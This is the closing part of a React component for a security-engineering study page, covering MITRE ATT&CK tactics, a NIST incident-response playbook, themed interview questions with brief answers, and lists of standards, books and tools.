              <ol>
                <li><strong>Reconnaissance</strong> -- Gathering information (OSINT, scanning)</li>
                <li><strong>Resource Development</strong> -- Setting up infrastructure</li>
                <li><strong>Initial Access</strong> -- Gaining a foothold (phishing, exploits)</li>
                <li><strong>Execution</strong> -- Running malicious code</li>
                <li><strong>Persistence</strong> -- Maintaining access</li>
                <li><strong>Privilege Escalation</strong> -- Gaining higher permissions</li>
                <li><strong>Defense Evasion</strong> -- Avoiding detection</li>
                <li><strong>Credential Access</strong> -- Stealing credentials</li>
                <li><strong>Discovery</strong> -- Understanding the environment</li>
                <li><strong>Lateral Movement</strong> -- Moving through the network</li>
                <li><strong>Collection</strong> -- Gathering target data</li>
                <li><strong>Command and Control</strong> -- Communicating with compromised systems</li>
                <li><strong>Exfiltration</strong> -- Stealing data</li>
                <li><strong>Impact</strong> -- Disrupting operations</li>
              </ol>

              <h3>Incident Response Playbook</h3>
              <div className="code-block">
{`# Incident Response Process (NIST SP 800-61)

# Phase 1: PREPARATION
# - Establish IR team with clear roles
# - Define severity levels: SEV1 (critical) through SEV4 (low)
# - Maintain runbooks for common scenarios
# - Practice with tabletop exercises

# Phase 2: DETECTION & ANALYSIS
# - SIEM alert triggers investigation
# - Determine scope: What systems? What data? How long?
# - Preserve evidence (disk images, memory dumps, log snapshots)
# - Classify severity and activate response team

# Phase 3: CONTAINMENT
# - Isolate affected systems (network segmentation, disable accounts)
# - Patch vulnerabilities, block attacker IPs, revoke credentials
# Example:
# aws ec2 modify-instance-attribute --instance-id i-abc123 --groups sg-isolate

# Phase 4: ERADICATION
# - Remove malware, backdoors, unauthorized accounts
# - Rebuild compromised systems from known-good images
# - Rotate ALL potentially compromised credentials

# Phase 5: RECOVERY
# - Restore from clean backups
# - Enhanced monitoring during return to production

# Phase 6: LESSONS LEARNED
# - Blameless post-incident review within 72 hours
# - Update detection rules, runbooks, and security controls`}
              </div>

              <div className="note note--success">
                <span className="note__icon">✅</span>
                <div className="note__content">
                  <strong>Key Security Operations Metrics:</strong>
                  <ul style={{ margin: '8px 0 0 0', paddingLeft: 20 }}>
                    <li><strong>MTTD:</strong> Mean Time to Detect. Industry average: 197 days.</li>
                    <li><strong>MTTR:</strong> Mean Time to Respond. Target: under 4 hours for critical.</li>
                    <li><strong>Dwell Time:</strong> Total time an attacker has access. Lower is better.</li>
                    <li><strong>False Positive Rate:</strong> Percentage of non-threat alerts. High rates cause alert fatigue.</li>
                    <li><strong>ATT&CK Coverage:</strong> Percentage of techniques with detection rules.</li>
                  </ul>
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 15: INTERVIEW QUESTIONS
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="interview-questions">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">💼</span> Interview Questions
              </h2>

              <p>
                The following 55+ questions are organized into themed groups covering the full breadth of security engineering interviews.
              </p>

              <div className="note note--info">
                <span className="note__icon">🔐</span>
                <div className="note__content">
                  <strong>Fundamentals & CIA Triad (8 Questions)</strong>
                  <ol style={{ margin: '8px 0 0 0', paddingLeft: 20 }}>
                    <li><strong>Explain the CIA triad with an example control for each.</strong> <em>Confidentiality (AES encryption), Integrity (SHA-256 checksums), Availability (multi-AZ deployment). All security maps back to these pillars.</em></li>
                    <li><strong>What is defense in depth?</strong> <em>Layered controls: WAF, input validation, parameterized queries, network segmentation, monitoring. No single layer is sufficient.</em></li>
                    <li><strong>Differentiate threat, vulnerability, and risk.</strong> <em>Threat: potential danger. Vulnerability: weakness. Risk = Threat x Vulnerability x Impact.</em></li>
                    <li><strong>Explain least privilege in cloud environments.</strong> <em>Use IAM with specific actions/resources, avoid wildcards, use SCPs, enable CloudTrail auditing.</em></li>
                    <li><strong>Authentication vs authorization?</strong> <em>Authentication: "Who are you?" Authorization: "What can you do?" OAuth handles authorization, OIDC adds authentication.</em></li>
                    <li><strong>How would you threat model a new microservice?</strong> <em>Use STRIDE for each component. Draw data flow diagrams, identify trust boundaries, enumerate threats, prioritize by risk.</em></li>
                    <li><strong>What is a security baseline?</strong> <em>Minimum set of security controls (e.g., CIS Benchmarks). Provides consistent, auditable security posture.</em></li>
                    <li><strong>Explain non-repudiation.</strong> <em>Prevents denying an action. Achieved through digital signatures, audit logs, and timestamping authorities.</em></li>
                  </ol>
                </div>
              </div>

              <div className="note note--tip">
                <span className="note__icon">🔑</span>
                <div className="note__content">
                  <strong>Authentication & Authorization (10 Questions)</strong>
                  <ol style={{ margin: '8px 0 0 0', paddingLeft: 20 }}>
                    <li><strong>Compare OAuth 2.0 and SAML.</strong> <em>OAuth: JSON/REST, for APIs and mobile. SAML: XML, for enterprise SSO. Use OAuth/OIDC for new apps, SAML for enterprise IdP integration.</em></li>
                    <li><strong>How does OAuth 2.0 Authorization Code with PKCE work?</strong> <em>Client generates verifier/challenge. After auth, exchanges code + verifier for tokens. Server verifies SHA256(verifier) matches challenge.</em></li>
                    <li><strong>JWT security concerns and mitigations?</strong> <em>Cannot revoke (use short expiry + refresh tokens), algorithm confusion (always whitelist algorithms), use RS256 over HS256 for public APIs.</em></li>
                    <li><strong>RBAC vs ABAC vs ReBAC?</strong> <em>RBAC: simple role-permission. ABAC: attribute-based, complex rules. ReBAC: relationship-based (Zanzibar). Most start with RBAC and evolve.</em></li>
                    <li><strong>How to implement passwordless authentication?</strong> <em>FIDO2/WebAuthn (hardware keys, biometrics), magic links, passkeys. WebAuthn is phishing-resistant, no shared secrets.</em></li>
                    <li><strong>What is session fixation?</strong> <em>Attacker sets known session ID, waits for victim to authenticate. Prevention: regenerate session ID after login.</em></li>
                    <li><strong>Handling credential stuffing?</strong> <em>Rate limiting, CAPTCHA, impossible travel detection, breach password checking (HIBP), MFA, exponential backoff.</em></li>
                    <li><strong>How does mTLS work?</strong> <em>Both client and server present certificates. Server verifies client cert against trusted CA. Used in zero trust, service mesh.</em></li>
                    <li><strong>Session token vs JWT?</strong> <em>Session: opaque, server state, revocable. JWT: self-contained, stateless, not easily revocable. Sessions for web apps, JWTs for microservices.</em></li>
                    <li><strong>Implementing SSO across multiple domains?</strong> <em>OIDC with centralized IdP. Each app validates tokens with IdP's public keys. Use redirect flow for cross-domain.</em></li>
                  </ol>
                </div>
              </div>

              <div className="note note--warning">
                <span className="note__icon">🔒</span>
                <div className="note__content">
                  <strong>Cryptography & Encryption (9 Questions)</strong>
                  <ol style={{ margin: '8px 0 0 0', paddingLeft: 20 }}>
                    <li><strong>Symmetric vs asymmetric encryption?</strong> <em>Symmetric: same key, fast (AES). Asymmetric: key pair, slower, solves key distribution. In practice: hybrid (asymmetric for key exchange, symmetric for data).</em></li>
                    <li><strong>Why Argon2 over bcrypt?</strong> <em>Argon2id is memory-hard, making GPU/ASIC attacks impractical. bcrypt is only CPU-hard. Argon2 won the Password Hashing Competition.</em></li>
                    <li><strong>What is forward secrecy?</strong> <em>Past sessions cannot be decrypted if server key is later compromised. TLS 1.3 mandates ephemeral ECDHE. TLS 1.2 allowed static RSA (no forward secrecy).</em></li>
                    <li><strong>How does envelope encryption work?</strong> <em>Data encrypted with DEK. DEK encrypted with KEK in KMS. Only encrypted DEK stored with data. Minimizes KMS calls.</em></li>
                    <li><strong>Why not ECB mode?</strong> <em>ECB encrypts blocks independently -- identical blocks produce identical ciphertext, leaking patterns. Use GCM (authenticated encryption).</em></li>
                    <li><strong>Digital signatures vs encryption?</strong> <em>Signatures: sign with private, verify with public (proves identity + integrity). Encryption: encrypt with public, decrypt with private (confidentiality).</em></li>
                    <li><strong>What is the birthday attack?</strong> <em>Finding any collision requires ~2^(n/2) operations. For 128-bit hash (MD5), ~2^64 is feasible. SHA-256 has 128-bit collision resistance.</em></li>
                    <li><strong>How to implement E2EE for messaging?</strong> <em>Signal Protocol: X3DH for initial key agreement, Double Ratchet for ongoing forward secrecy. Server never has plaintext access.</em></li>
                    <li><strong>Quantum computing impact on crypto?</strong> <em>Shor's breaks RSA/ECC. Grover's weakens symmetric (AES-256 to AES-128 equivalent). NIST standardized ML-KEM (Kyber), ML-DSA (Dilithium).</em></li>
                  </ol>
                </div>
              </div>

              <div className="note note--info">
                <span className="note__icon">🌐</span>
                <div className="note__content">
                  <strong>Web Security & OWASP (10 Questions)</strong>
                  <ol style={{ margin: '8px 0 0 0', paddingLeft: 20 }}>
                    <li><strong>Name and explain the OWASP Top 10 top 3.</strong> <em>A01: Broken Access Control (IDOR, enforce server-side). A02: Cryptographic Failures (encrypt at rest/transit). A03: Injection (parameterized queries, output encoding).</em></li>
                    <li><strong>How does CSP prevent XSS?</strong> <em>CSP tells browser which content sources are allowed. script-src 'self' blocks inline scripts. Even injected scripts are blocked by browser.</em></li>
                    <li><strong>Stored vs reflected vs DOM-based XSS?</strong> <em>Stored: in DB, affects all viewers. Reflected: in URL, requires clicking link. DOM-based: client-side JS, server never sees attack.</em></li>
                    <li><strong>Preventing CSRF in SPAs?</strong> <em>SameSite cookies, custom request headers, CSRF tokens. SPAs with Bearer tokens in Authorization header are inherently CSRF-safe.</em></li>
                    <li><strong>SSRF and cloud metadata?</strong> <em>SSRF accesses 169.254.169.254 to steal IAM credentials. Prevention: URL allowlisting, IMDSv2, network segmentation.</em></li>
                    <li><strong>CORS misconfiguration risks?</strong> <em>Reflecting Origin with credentials:true allows any site to read authenticated responses. Use explicit origin allowlist.</em></li>
                    <li><strong>Securing file uploads?</strong> <em>Validate magic bytes, limit size, malware scan, store outside webroot, random filenames, serve from separate domain.</em></li>
                    <li><strong>Deserialization vulnerabilities?</strong> <em>Untrusted data deserialized into objects can trigger code execution. Never deserialize untrusted data. Use JSON/protobuf.</em></li>
                    <li><strong>Clickjacking prevention?</strong> <em>X-Frame-Options: DENY prevents embedding in iframes. CSP frame-ancestors is the modern replacement.</em></li>
                    <li><strong>HTTP request smuggling?</strong> <em>Exploits Content-Length vs Transfer-Encoding disagreements between proxy and backend. Use HTTP/2 end-to-end.</em></li>
                  </ol>
                </div>
              </div>

              <div className="note note--tip">
                <span className="note__icon">🏗️</span>
                <div className="note__content">
                  <strong>Architecture & Infrastructure (10 Questions)</strong>
                  <ol style={{ margin: '8px 0 0 0', paddingLeft: 20 }}>
                    <li><strong>Explain Zero Trust architecture.</strong> <em>Never trust, always verify. Start with identity (MFA+SSO), add device trust, microsegmentation, continuous monitoring. Eliminate VPN.</em></li>
                    <li><strong>Managing secrets in Kubernetes?</strong> <em>K8s Secrets are base64 only. Use External Secrets Operator, Sealed Secrets, or Vault Agent Injector. Enable etcd encryption.</em></li>
                    <li><strong>Securing a microservices architecture?</strong> <em>mTLS between services, API gateway with auth/rate limiting, network policies, centralized identity, secrets management, container scanning.</em></li>
                    <li><strong>WAF capabilities and limitations?</strong> <em>Inspects HTTP against rules (OWASP CRS). Limitations: bypassed with encoding, false positives, no logic flaw protection. One layer of defense.</em></li>
                    <li><strong>Securing an AWS account?</strong> <em>Root: MFA, no keys. IAM: least privilege, SCPs. Network: VPC with private subnets. Data: S3 block public, encryption. Logging: CloudTrail, GuardDuty.</em></li>
                    <li><strong>SLSA framework?</strong> <em>Supply-chain Levels for Software Artifacts. 4 levels from basic build provenance to fully verified. Prevents source/build/dependency compromise.</em></li>
                    <li><strong>Cloud network segmentation?</strong> <em>VPC with public/private subnets, security groups, NACLs, transit gateway, private link, K8s network policies (Calico/Cilium).</em></li>
                    <li><strong>DDoS mitigation?</strong> <em>Types: volumetric, protocol, application. CDN: anycast absorbs traffic, rate limiting at edge, WAF rules, challenge pages.</em></li>
                    <li><strong>Secure CI/CD pipeline?</strong> <em>Signed commits, branch protection, SAST/DAST scanning, dependency scanning, container scanning, image signing, OIDC federation.</em></li>
                    <li><strong>Shared responsibility model?</strong> <em>Provider: infrastructure. Customer: workloads, data, IAM. Division varies: IaaS (customer does most) to SaaS (provider does most).</em></li>
                  </ol>
                </div>
              </div>

              <div className="note note--warning">
                <span className="note__icon">🚨</span>
                <div className="note__content">
                  <strong>Incident Response & Operations (8 Questions)</strong>
                  <ol style={{ margin: '8px 0 0 0', paddingLeft: 20 }}>
                    <li><strong>Walk through your IR process.</strong> <em>NIST: Preparation, Detection/Analysis, Containment, Eradication, Recovery, Lessons Learned. Communicate with stakeholders throughout.</em></li>
                    <li><strong>Investigating a suspected data breach?</strong> <em>Preserve logs, determine scope, identify attack vector, contain breach, assess regulatory obligations (GDPR 72h), engage legal, remediate.</em></li>
                    <li><strong>MITRE ATT&CK framework usage?</strong> <em>Map detection coverage, identify gaps, guide red team exercises, classify incidents. Purple team validates detections against ATT&CK.</em></li>
                    <li><strong>Reducing alert fatigue?</strong> <em>Tune rules, prioritize alerts, SOAR for automated triage, correlate alerts into incidents, retire stale rules.</em></li>
                    <li><strong>What logging for a critical application?</strong> <em>Auth events, authz decisions, data access, admin actions, API calls, config changes, errors. Structured JSON, centralized, never log PII/secrets.</em></li>
                    <li><strong>Handling ransomware?</strong> <em>Isolate systems, assess scope, DO NOT pay ransom. Restore from immutable backups. Investigate root cause. Prevention: offline backups, EDR, segmentation.</em></li>
                    <li><strong>Red team vs penetration test?</strong> <em>Pentest: scoped, finds technical vulnerabilities. Red team: simulates adversary, tests detection/response, broader scope, may include social engineering.</em></li>
                    <li><strong>Implementing a bug bounty?</strong> <em>Define scope, safe harbor policy, reward tiers by CVSS, use platform (HackerOne), establish SLAs, start private then expand to public.</em></li>
                  </ol>
                </div>
              </div>

              <div className="note note--success">
                <span className="note__icon">💻</span>
                <div className="note__content">
                  <strong>Coding & Implementation (10 Questions)</strong>
                  <ol style={{ margin: '8px 0 0 0', paddingLeft: 20 }}>
                    <li><strong>Implement a sliding window rate limiter.</strong> <em>Redis sorted sets. Remove expired entries, add current timestamp, count. Return X-RateLimit headers. Handle distributed with Redis clustering.</em></li>
                    <li><strong>Write input validation for a search feature.</strong> <em>Trim whitespace, reject empty, validate length, strip HTML, escape special characters, allowlist regex, normalize Unicode.</em></li>
                    <li><strong>JWT with refresh token rotation.</strong> <em>Short access (15 min) + long refresh (7 days). On refresh: issue new pair, invalidate old. Detect reuse: invalidate all tokens for user.</em></li>
                    <li><strong>Secure password hashing with migration support.</strong> <em>Argon2id with recommended params. On login: verify old hash, re-hash with Argon2id if using legacy algorithm. Gradual migration.</em></li>
                    <li><strong>Implement HMAC request signing.</strong> <em>Canonical request: method + path + sorted params + timestamp + body hash. HMAC-SHA256(secret, canonical). Reject if timestamp older than 5 minutes.</em></li>
                    <li><strong>Write a CSP violation reporting endpoint.</strong> <em>Accept POST with CSP report JSON. Parse violated-directive, blocked-uri. Log to SIEM. Aggregate by directive. Alert on new patterns.</em></li>
                    <li><strong>Implement TOTP verifier.</strong> <em>TOTP = HOTP(secret, floor(time/30)). HMAC-SHA1 truncated to 6 digits. Accept +/- 1 window. Store last counter for replay prevention.</em></li>
                    <li><strong>Detect and prevent SQL injection in dynamic queries.</strong> <em>Use parameterized queries always. If unavoidable: strict allowlist for identifiers, quote/escape values, reject SQL keywords.</em></li>
                    <li><strong>Implement an encrypted key-value store.</strong> <em>AES-256-GCM per record. HKDF for per-record keys from master. Store nonce with ciphertext. Support key rotation with versioning.</em></li>
                    <li><strong>Write security headers middleware.</strong> <em>Set HSTS, CSP, X-Content-Type-Options, X-Frame-Options, Referrer-Policy, Permissions-Policy. Nonce generation for inline scripts.</em></li>
                  </ol>
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 16: REFERENCES
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="references">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">📖</span> References & Further Reading
              </h2>

              <h3>Standards & Frameworks</h3>
              <ul>
                <li><strong>OWASP Top 10 (2021)</strong> - The definitive list of web application security risks.</li>
                <li><strong>OWASP API Security Top 10 (2023)</strong> - API-specific security risks and mitigations.</li>
                <li><strong>NIST Cybersecurity Framework (CSF) 2.0</strong> - Comprehensive framework: Govern, Identify, Protect, Detect, Respond, Recover.</li>
                <li><strong>NIST SP 800-63 (Digital Identity Guidelines)</strong> - Authoritative guidance on authentication, identity proofing, and federation.</li>
                <li><strong>NIST SP 800-61 (Incident Response Guide)</strong> - Standard incident response methodology.</li>
                <li><strong>MITRE ATT&CK Framework</strong> - Comprehensive knowledge base of adversary tactics and techniques.</li>
                <li><strong>CIS Benchmarks</strong> - Consensus-based security configuration guidelines.</li>
                <li><strong>SLSA Framework</strong> - Guidelines for software supply chain integrity.</li>
              </ul>

              <h3>Books</h3>
              <ul>
                <li><strong>"The Web Application Hacker's Handbook"</strong> by Dafydd Stuttard and Marcus Pinto - Web application security testing and attack techniques.</li>
                <li><strong>"Cryptography Engineering"</strong> by Ferguson, Schneier, and Kohno - Practical cryptography for engineers.</li>
                <li><strong>"Threat Modeling: Designing for Security"</strong> by Adam Shostack - Systematic approach to finding security threats.</li>
                <li><strong>"Zero Trust Networks"</strong> by Evan Gilman and Doug Barth - Implementing zero trust architecture.</li>
                <li><strong>"Security Engineering"</strong> by Ross Anderson - Comprehensive security engineering textbook.</li>
                <li><strong>"Hacking: The Art of Exploitation"</strong> by Jon Erickson - Deep technical exploitation and defense.</li>
                <li><strong>"Practical Cloud Security"</strong> by Chris Dotson - Cloud security architecture for AWS, Azure, and GCP.</li>
              </ul>

              <h3>Online Resources</h3>
              <ul>
                <li><strong>PortSwigger Web Security Academy</strong> - Free, hands-on web security training with labs.</li>
                <li><strong>HackTheBox / TryHackMe</strong> - Practice platforms for offensive security.</li>
                <li><strong>SANS Reading Room</strong> - Extensive security research library.</li>
                <li><strong>Google BeyondCorp Papers</strong> - Original zero trust implementation papers.</li>
                <li><strong>Cloudflare Learning Center</strong> - Explanations of DDoS, DNS, TLS, and web security.</li>
                <li><strong>Mozilla Web Security Guidelines</strong> - Practical security configuration guidance.</li>
                <li><strong>OWASP Cheat Sheet Series</strong> - Quick reference for secure coding practices.</li>
              </ul>

              <h3>Tools & Frameworks</h3>
              <div className="table-responsive">
                <table className="comparison-table">
                  <thead>
                    <tr>
                      <th>Category</th>
                      <th>Tools</th>
                    </tr>
                  </thead>
                  <tbody>
                    <tr>
                      <td><strong>SAST (Static Analysis)</strong></td>
                      <td>CodeQL, Semgrep, SonarQube, Checkmarx, Snyk Code</td>
                    </tr>
                    <tr>
                      <td><strong>DAST (Dynamic Analysis)</strong></td>
                      <td>Burp Suite, OWASP ZAP, Nuclei, Nikto</td>
                    </tr>
                    <tr>
                      <td><strong>SCA (Dependency Scanning)</strong></td>
                      <td>Snyk, Dependabot, Renovate, FOSSA, Grype</td>
                    </tr>
                    <tr>
                      <td><strong>Container Scanning</strong></td>
                      <td>Trivy, Grype, Snyk Container, Prisma Cloud</td>
                    </tr>
                    <tr>
                      <td><strong>Secrets Management</strong></td>
                      <td>HashiCorp Vault, AWS Secrets Manager, Azure Key Vault, CyberArk</td>
                    </tr>
                    <tr>
                      <td><strong>Secrets Detection</strong></td>
                      <td>gitleaks, trufflehog, detect-secrets, GitHub Secret Scanning</td>
                    </tr>
                    <tr>
                      <td><strong>SIEM / Monitoring</strong></td>
                      <td>Splunk, Elastic SIEM, Datadog Security, Chronicle, Sentinel</td>
                    </tr>
                    <tr>
                      <td><strong>Identity / SSO</strong></td>
                      <td>Okta, Auth0, Azure AD, Keycloak, FusionAuth</td>
                    </tr>
                    <tr>
                      <td><strong>Service Mesh</strong></td>
                      <td>Istio, Linkerd, Consul Connect, Cilium</td>
                    </tr>
                    <tr>
                      <td><strong>WAF</strong></td>
                      <td>Cloudflare WAF, AWS WAF, ModSecurity, Fastly Next-Gen WAF</td>
                    </tr>
                  </tbody>
                </table>
              </div>

              <div className="note note--success">
                <span className="note__icon">✅</span>
                <div className="note__content">
                  <strong>Interview Preparation Strategy:</strong>
                  <ol style={{ margin: '8px 0 0 0', paddingLeft: 20 }}>
                    <li><strong>Know the CIA Triad Cold:</strong> Every security answer should map back to confidentiality, integrity, or availability.</li>
                    <li><strong>Master the OWASP Top 10:</strong> Explain each vulnerability, give a concrete example, and describe prevention.</li>
                    <li><strong>Understand Crypto Primitives:</strong> Know symmetric vs asymmetric, why hybrid encryption exists, and never roll your own crypto.</li>
                    <li><strong>Practice Threat Modeling:</strong> For any system design question, identify threats using STRIDE, propose mitigations.</li>
                    <li><strong>Hands-On Practice:</strong> Complete PortSwigger labs, practice on HackTheBox, build a secure application.</li>
                    <li><strong>Stay Current:</strong> Follow security advisories, read post-incident reports (SolarWinds, Log4Shell, xz backdoor).</li>
                    <li><strong>Know Zero Trust:</strong> Explain principles, BeyondCorp, and incremental adoption in legacy environments.</li>
                  </ol>
                </div>
              </div>
            </div>
          </AnimatedSection>

        </main>
      </div>
    </div>
  );
}

export default SecurityFundamentals;
